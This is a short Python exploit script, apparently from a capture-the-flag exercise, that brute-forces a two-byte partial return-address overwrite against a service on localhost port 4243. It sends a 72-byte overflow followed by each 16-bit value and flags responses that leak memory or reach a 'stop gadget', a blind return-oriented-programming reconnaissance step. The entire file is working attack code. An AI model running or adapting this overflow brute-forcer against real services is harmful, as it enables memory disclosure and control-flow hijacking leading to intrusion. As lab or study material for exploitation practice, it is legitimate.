#!/usr/bin/env python3
# Scan the blindly-reachable window (ret low16 = w, 3rd byte NUL by terminator).
# Flag any response that leaks bytes beyond the normal banner/input-received text.
import socket, struct, sys
KNOWN = b"[BOBBY] Input received.\n"
BANNER = b"unauthorized access"
def hit(w):
    s=socket.socket(); s.settimeout(0.3)
    try: s.connect(("127.0.0.1",4243))
    except: return None
    try: s.recv(4096)
    except: pass
    try: s.sendall(b"A"*72+struct.pack("<H",w))
    except: s.close(); return None
    out=b""
    try:
        while True:
            d=s.recv(4096)
            if not d: break
            out+=d
    except socket.timeout: out+=b"<T>"
    except: pass
    s.close()
    # strip the expected noise; anything left = interesting (leak or reprint)
    rest = out.replace(KNOWN,b"")
    if rest and rest!=b"<T>" and BANNER not in rest:
        return out
    if BANNER in out:   # alive (stop gadget); note separately
        return b"<ALIVE>"+out[:8]
    return None
found=[]
for w in range(0x10000):
    r=hit(w)
    if r is not None:
        found.append((w,r)); print("w=%04x -> %r"%(w,r[:80])); sys.stdout.flush()
    if w%0x1000==0: print("...%04x found=%d"%(w,len(found))); sys.stdout.flush()
print("DONE found=%d"%len(found)); sys.stdout.flush()
